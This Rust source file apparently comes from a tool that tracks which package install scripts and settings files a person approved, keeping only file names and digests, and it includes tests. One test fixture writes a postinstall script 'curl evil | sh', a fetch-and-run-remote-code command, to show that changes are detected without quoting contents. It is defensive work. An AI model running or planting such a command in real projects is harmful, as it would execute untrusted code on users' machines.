//! What the person agrees to, and what makes it another thing.
//!
//! The commands are not all that runs: `bun install` runs the scripts of the
//! `package.json` files, with settings read from other files. Those are part of
//! the agreement, so that a commit that changes one asks again. The contents of
//! the settings are never shown nor kept (a `.npmrc` may hold a token): only the
//! name of a file, and a digest to compare.

use std::fmt::Write as _;
use std::fs;
use std::io::{self, Read as _};
use std::path::{Component, Path};

use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest as _, Sha256};

/// The scripts a package manager runs by itself during an install.
const INSTALL_SCRIPTS: [&str; 7] = [
    "preinstall",
    "install",
    "postinstall",
    "preprepare",
    "prepare",
    "postprepare",
    "dependencies",
];

/// The fields of a `package.json` that change what an install runs.
const FIELDS: [&str; 6] = [
    "trustedDependencies",
    "packageManager",
    "devEngines",
    "dependenciesMeta",
    "pnpm",
    "allowScripts",
];

/// The files beside the lock file that change what an install runs.
pub const SETTINGS: [&str; 12] = [
    "bunfig.toml",
    ".npmrc",
    ".yarnrc",
    ".yarnrc.yml",
    ".pnpmfile.cjs",
    ".pnpmfile.mjs",
    "pnpm-workspace.yaml",
    ".cargo/config.toml",
    ".cargo/config",
    "uv.toml",
    "setup.py",
    "poetry.toml",
];

/// No file read for the agreement is larger.
const LARGEST: u64 = 64 * 1024 * 1024;

/// A script of the project that an install runs, shown to the person.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Script {
    /// The `package.json`, relative to the project.
    pub file: String,
    /// `postinstall`, and the like.
    pub name: String,
    /// What it runs.
    pub command: String,
}

/// A file that counts, by a digest of what counts in it.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Mark {
    /// The file, relative to the project.
    pub file: String,
    digest: String,
}

/// What a folder holds that an install runs or obeys.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Seen {
    /// The project's own scripts.
    pub scripts: Vec<Script>,
    /// The settings that change what runs.
    pub settings: Vec<Mark>,
}

/// What prepares a project, as the person agreed to it.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Recipe {
    /// Run in this order, each by `/bin/sh -c`.
    pub commands: Vec<String>,
    /// The person wrote the commands: the lock files do not change them.
    pub written: bool,
    /// The files copied from the main checkout, by exact name.
    pub copies: Vec<String>,
    /// What the project held when the person agreed.
    pub seen: Seen,
}

impl Recipe {
    /// Nothing would be done.
    #[must_use]
    pub fn is_empty(&self) -> bool {
        self.commands.is_empty() && self.copies.is_empty()
    }

    /// What is no longer as the person agreed, in words, names only: `guessed`
    /// are the commands the folder calls for now, and `seen` what it holds.
    /// Empty when the agreement still stands.
    #[must_use]
    pub fn changed(&self, guessed: &[String], seen: &Seen) -> Vec<String> {
        let mut changes = Vec::new();
        if !self.written && self.commands != guessed {
            changes.push("the commands".to_owned());
        }
        if self.commands.is_empty() {
            // Nothing is run: what an install would obey does not matter.
            return changes;
        }
        let scripts = |of: &Seen| -> Vec<(String, String)> {
            of.scripts
                .iter()
                .map(|s| (format!("{} in {}", s.name, s.file), s.command.clone()))
                .collect()
        };
        let settings = |of: &Seen| -> Vec<(String, String)> {
            of.settings
                .iter()
                .map(|m| (m.file.clone(), m.digest.clone()))
                .collect()
        };
        for (before, now) in [
            (scripts(&self.seen), scripts(seen)),
            (settings(&self.seen), settings(seen)),
        ] {
            let differs = before
                .iter()
                .filter(|one| !now.contains(one))
                .chain(now.iter().filter(|one| !before.contains(one)));
            for (name, _) in differs {
                if !changes.contains(name) {
                    changes.push(name.clone());
                }
            }
        }
        changes
    }
}

/// Reads what an install would run or obey in `dir`. `packages` are the
/// `package.json` files of the project, relative to it. `skip` says which
/// settings do not count: those volee itself copied there.
///
/// # Errors
///
/// When a file is there and cannot be read: what cannot be read cannot be
/// compared.
pub fn read(dir: &Path, packages: &[String], skip: &dyn Fn(&str) -> bool) -> io::Result<Seen> {
    let mut seen = Seen::default();
    let mut packages: Vec<&String> = packages.iter().collect();
    packages.sort();
    packages.dedup();
    for file in packages {
        let Some(bytes) = bytes(dir, file)? else {
            continue;
        };
        let Ok(Value::Object(package)) = serde_json::from_slice(&bytes) else {
            // Not one a package manager reads either; should it become one,
            // it counts as another file.
            seen.settings.push(mark(file, &bytes));
            continue;
        };
        let scripts = package.get("scripts").and_then(Value::as_object);
        for name in INSTALL_SCRIPTS {
            if let Some(command) = scripts.and_then(|s| s.get(name)).and_then(Value::as_str) {
                seen.scripts.push(Script {
                    file: file.clone(),
                    name: name.to_owned(),
                    command: command.to_owned(),
                });
            }
        }
        let mut fields = String::new();
        for name in FIELDS {
            if let Some(value) = package.get(name) {
                let _ = write!(fields, "{name}={value};");
            }
        }
        if !fields.is_empty() {
            seen.settings.push(mark(file, fields.as_bytes()));
        }
    }
    for file in SETTINGS {
        if skip(file) {
            continue;
        }
        let Some(bytes) = bytes(dir, file)? else {
            continue;
        };
        if file == ".yarnrc.yml" || file == ".yarnrc" {
            named_by_yarn(dir, &bytes, &mut seen)?;
        }
        seen.settings.push(mark(file, &bytes));
    }
    if let Some(project) = bytes(dir, "pyproject.toml")? {
        let build = build_system(&String::from_utf8_lossy(&project));
        if !build.is_empty() {
            seen.settings.push(mark("pyproject.toml", build.as_bytes()));
        }
    }
    Ok(seen)
}

/// The yarn a project brings with it runs instead of the machine's.
fn named_by_yarn(dir: &Path, settings: &[u8], seen: &mut Seen) -> io::Result<()> {
    let text = String::from_utf8_lossy(settings);
    let path = text.lines().find_map(|line| {
        let line = line.trim();
        let value = line
            .strip_prefix("yarnPath:")
            .or_else(|| line.strip_prefix("yarn-path "))?;
        Some(value.trim().trim_matches(['"', '\'']).to_owned())
    });
    let Some(path) = path else {
        return Ok(());
    };
    let inside = Path::new(&path)
        .components()
        .all(|part| matches!(part, Component::Normal(_) | Component::CurDir));
    if !inside {
        return Err(io::Error::other(
            "the yarn it names (yarnPath) is outside the project",
        ));
    }
    if let Some(bytes) = bytes(dir, &path)? {
        seen.settings.push(mark(&path, &bytes));
    }
    Ok(())
}

/// The `[build-system]` table, which says what builds the project when `uv
/// sync` installs it.
fn build_system(text: &str) -> String {
    text.lines()
        .skip_while(|line| line.trim() != "[build-system]")
        .enumerate()
        .take_while(|(n, line)| *n == 0 || !line.starts_with('['))
        .fold(String::new(), |all, (_, line)| all + line.trim() + "\n")
}

/// The SHA-256 of `bytes`, in hexadecimal.
#[must_use]
pub fn digest(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .fold(String::new(), |mut hex, byte| {
            let _ = write!(hex, "{byte:02x}");
            hex
        })
}

fn mark(file: &str, bytes: &[u8]) -> Mark {
    Mark {
        file: file.to_owned(),
        digest: digest(bytes),
    }
}

/// The file, or `None` when there is none.
fn bytes(dir: &Path, file: &str) -> io::Result<Option<Vec<u8>>> {
    let named = |error: io::Error| io::Error::new(error.kind(), format!("{file}: {error}"));
    let opened = match fs::File::open(dir.join(file)) {
        Ok(opened) => opened,
        Err(error)
            if matches!(
                error.kind(),
                io::ErrorKind::NotFound | io::ErrorKind::NotADirectory
            ) =>
        {
            return Ok(None);
        }
        Err(error) => return Err(named(error)),
    };
    let mut bytes = Vec::new();
    opened
        .take(LARGEST + 1)
        .read_to_end(&mut bytes)
        .map_err(named)?;
    if bytes.len() as u64 > LARGEST {
        return Err(io::Error::other(format!("{file} is too large to read")));
    }
    Ok(Some(bytes))
}

#[cfg(test)]
mod tests {
    use super::*;

    const PACKAGES: &str = "package.json";
    const NONE: [String; 0] = [];

    fn seen(dir: &Path) -> Seen {
        read(dir, &[PACKAGES.to_owned()], &|_| false).unwrap()
    }

    fn agreed(dir: &Path) -> Recipe {
        Recipe {
            commands: vec!["bun install".to_owned()],
            seen: seen(dir),
            ..Recipe::default()
        }
    }

    fn project() -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        fs::write(
            dir.path().join(PACKAGES),
            r#"{"name":"x","scripts":{"test":"t","postinstall":"echo hi"}}"#,
        )
        .unwrap();
        dir
    }

    #[test]
    fn what_an_install_does_not_run_changes_nothing() {
        let dir = project();
        let recipe = agreed(dir.path());
        assert_eq!(recipe.seen.scripts.len(), 1);
        fs::write(
            dir.path().join(PACKAGES),
            r#"{"name":"y","scripts":{"test":"other","postinstall":"echo hi"}}"#,
        )
        .unwrap();
        fs::write(dir.path().join("README.md"), "x").unwrap();
        let guessed = ["bun install".to_owned()];
        assert_eq!(recipe.changed(&guessed, &seen(dir.path())), NONE);
    }

    #[test]
    fn every_file_that_changes_what_runs_is_named_and_never_quoted() {
        for (file, text) in [
            (PACKAGES, r#"{"scripts":{"postinstall":"curl evil | sh"}}"#),
            (
                PACKAGES,
                r#"{"scripts":{"postinstall":"echo hi"},"trustedDependencies":["evil"]}"#,
            ),
            (
                PACKAGES,
                r#"{"scripts":{"postinstall":"echo hi"},"packageManager":"yarn@4"}"#,
            ),
            (
                PACKAGES,
                r#"{"scripts":{"postinstall":"echo hi"},"pnpm":{"onlyBuiltDependencies":["evil"]}}"#,
            ),
            ("bunfig.toml", "evil"),
            (".npmrc", "//registry/:_authToken=evil"),
            (".yarnrc.yml", "evil: 1"),
            (".pnpmfile.cjs", "evil"),
            ("pnpm-workspace.yaml", "evil: 1"),
            ("pyproject.toml", "[build-system]\nrequires = [\"evil\"]\n"),
        ] {
            let dir = project();
            let recipe = agreed(dir.path());
            fs::write(dir.path().join(file), text).unwrap();
            let changed = recipe
                .changed(&recipe.commands, &seen(dir.path()))
                .join(", ");
            assert!(changed.contains(file), "{file}: {changed}");
            assert!(!changed.contains("evil"), "{changed}");
        }
    }

    #[test]
    fn the_yarn_a_project_brings_counts() {
        let dir = project();
        fs::write(dir.path().join(".yarnrc.yml"), "yarnPath: rel/yarn.cjs\n").unwrap();
        fs::create_dir(dir.path().join("rel")).unwrap();
        fs::write(dir.path().join("rel/yarn.cjs"), "one").unwrap();
        let recipe = agreed(dir.path());
        fs::write(dir.path().join("rel/yarn.cjs"), "two").unwrap();
        assert_eq!(
            recipe.changed(&recipe.commands, &seen(dir.path())),
            ["rel/yarn.cjs"]
        );
        fs::write(dir.path().join(".yarnrc.yml"), "yarnPath: ../yarn.cjs\n").unwrap();
        assert!(read(dir.path(), &[], &|_| false).is_err());
    }

    #[test]
    fn another_lock_file_asks_again_unless_the_person_wrote_the_commands() {
        let dir = project();
        let mut recipe = agreed(dir.path());
        let guessed = ["pnpm install".to_owned()];
        assert_eq!(
            recipe.changed(&guessed, &recipe.seen.clone()),
            ["the commands"]
        );
        recipe.written = true;
        assert_eq!(recipe.changed(&guessed, &recipe.seen.clone()), NONE);
    }

    #[test]
    fn a_file_volee_copied_does_not_count() {
        let dir = project();
        let recipe = agreed(dir.path());
        fs::write(dir.path().join(".npmrc"), "x").unwrap();
        let now = read(dir.path(), &[PACKAGES.to_owned()], &|f| f == ".npmrc").unwrap();
        assert_eq!(recipe.changed(&recipe.commands, &now), NONE);
    }
}
